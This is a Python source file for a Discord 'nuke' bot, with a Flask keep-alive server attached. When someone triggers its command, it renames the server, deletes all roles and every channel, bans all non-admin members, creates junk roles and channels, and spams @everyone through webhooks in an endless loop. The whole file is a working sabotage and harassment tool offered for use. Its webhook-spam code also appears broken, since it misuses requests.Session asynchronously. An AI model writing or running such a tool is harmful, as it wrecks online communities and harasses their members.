
import discord 
from discord.ext import commands
import asyncio
import requests
import time
import random
import os
from flask import Flask
from threading import Thread

app = Flask(__name__)

@app.route("/")
def home():
    return "Bot dang chay"

def run_web():
    app.run(host="0.0.0.0", port=int(os.getenv("PORT", 10000)))

Thread(target=run_web, daemon=True).start()
print("=" * 50)
TOKEN = os.getenv("DISCORD_TOKEN", "").strip()
print("=" * 50)

if not TOKEN:
    print("[!] Token khong duoc de trong!")
    exit()

intents = discord.Intents.all()
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="!", intents=intents)

webhook_urls = []
webhook_lock = asyncio.Lock()

@bot.event
async def on_ready():
    print("[*] Logged in as", bot.user)
    bot.loop.create_task(spam_webhooks_loop())

async def create_webhook(channel, webhook_name="lol", max_attempts=3):
    for attempt in range(max_attempts):
        try:
            webhook = await channel.create_webhook(name=webhook_name)
            return webhook
        except Exception as e:
            if attempt < max_attempts - 1:
                await asyncio.sleep(2 ** attempt)
            else:
                print("[*] Failed to create webhook:", e)
                return None
    return None

async def ban_all_members(guild):
    print("[*] Starting to ban all members...")
    banned_count = 0
    failed_count = 0
    
    for member in guild.members:
        if member == bot.user:
            continue
        if member.guild_permissions.administrator:
            print("[*] Skipping admin:", member.name)
            continue
            
        try:
            await member.ban(reason="Nuked by bot")
            banned_count += 1
            print("[*] Banned:", member.name)
            await asyncio.sleep(0.5)
        except Exception as e:
            failed_count += 1
            print("[*] Failed to ban", member.name, ":", e)
    
    print("[*] Ban complete - Banned:", banned_count, ", Failed:", failed_count)

async def delete_all_roles(guild):
    print("[*] Deleting all existing roles...")
    deleted_count = 0
    failed_count = 0
    
    roles_to_delete = [role for role in guild.roles if role != guild.default_role and role < guild.me.top_role]
    
    delete_tasks = []
    for role in roles_to_delete:
        delete_tasks.append(delete_role_safe(role))
    
    results = await asyncio.gather(*delete_tasks, return_exceptions=True)
    
    for result in results:
        if isinstance(result, Exception):
            failed_count += 1
        elif result is True:
            deleted_count += 1
    
    print("[*] Role deletion complete - Deleted:", deleted_count, ", Failed:", failed_count)

async def delete_role_safe(role):
    try:
        await role.delete()
        print("[*] Deleted role:", role.name)
        return True
    except Exception as e:
        print("[*] Failed to delete role", role.name, ":", e)
        return False

async def create_role_batch(guild, role_name, role_color, start_index, batch_size):
    tasks = []
    for i in range(batch_size):
        tasks.append(create_single_role(guild, role_name, role_color, start_index + i))
    return await asyncio.gather(*tasks, return_exceptions=True)

async def create_single_role(guild, role_name, role_color, index):
    try:
        color = discord.Color.random() if role_color.lower() == "random" else discord.Color.default()
        role = await guild.create_role(name=role_name, color=color, hoist=False, mentionable=False)
        print("[*] Created role", index + 1, ":", role_name)
        return role
    except Exception as e:
        print("[*] Failed to create role", index + 1, ":", e)
        return None

@bot.command()
async def nuke(ctx):
    global webhook_urls
    channel_count = 5
    channel_name = "lol"
    webhook_name = "lol"
    message = "@everyone"
    server_name = "lol"
    ban_members_flag = True
    create_roles_flag = True
    role_count = 50
    role_name = "get-nuked"
    role_color = "random"

    guild = ctx.guild

    try:
        await guild.edit(name=server_name)
        print("[*] Server name changed to:", server_name)
    except Exception as e:
        print("[*] Failed to change server name:", e)

    if create_roles_flag:
        await delete_all_roles(guild)
        
        print("[*] Starting fast role creation - Creating", role_count, "roles...")
        batch_size = 10
        role_tasks = []
        
        for i in range(0, role_count, batch_size):
            current_batch = min(batch_size, role_count - i)
            role_tasks.append(create_role_batch(guild, role_name, role_color, i, current_batch))
        
        role_results = await asyncio.gather(*role_tasks, return_exceptions=True)
        
        created = 0
        for batch_result in role_results:
            if isinstance(batch_result, list):
                created += sum(1 for r in batch_result if r is not None and not isinstance(r, Exception))
        
        print("[*] Fast role creation complete - Created:", created, "/", role_count, "roles")

    if ban_members_flag:
        await ban_all_members(guild)

    print("[*] Deleting all channels...")
    delete_tasks = [channel.delete() for channel in guild.channels]
    await asyncio.gather(*delete_tasks, return_exceptions=True)

    async with webhook_lock:
        webhook_urls.clear()

    async def setup_channel(index):
        try:
            channel = await guild.create_text_channel(channel_name)
            webhook = await create_webhook(channel, webhook_name)
            if webhook:
                async with webhook_lock:
                    webhook_urls.append(webhook.url)
                print("[*] Created channel and webhook for index:", index)
            else:
                print("[*] Failed to create webhook for channel index:", index)
        except Exception as e:
            print("[*] Error creating channel/webhook:", e)

    create_tasks = [setup_channel(i) for i in range(channel_count)]
    await asyncio.gather(*create_tasks, return_exceptions=True)

    async with requests.Session() as session:
        async with webhook_lock:
            current_webhooks = webhook_urls.copy()
        
        for url in current_webhooks:
            try:
                async with session.post(url, json={"content": message}) as resp:
                    if resp.status == 204:
                        print("[*] Initial message sent")
                    else:
                        print("[*] Failed to send initial message")
                    await asyncio.sleep(0.5)
            except Exception as e:
                print("[*] Failed to send initial message:", e)

async def spam_webhooks_loop():
    await asyncio.sleep(5)
    
    async with requests.Session() as session:
        while True:
            message = "Hello!"
            interval = 1.0

            async with webhook_lock:
                current_webhooks = webhook_urls.copy()

            for url in current_webhooks:
                try:
                    async with session.post(url, json={"content": message}) as resp:
                        if resp.status != 204:
                            print("[*] Failed to send message via webhook")
                        await asyncio.sleep(0.5)
                except Exception:
                    print("[*] Failed to send message via webhook")

            await asyncio.sleep(interval)

if __name__ == "__main__":
    bot.run(TOKEN)
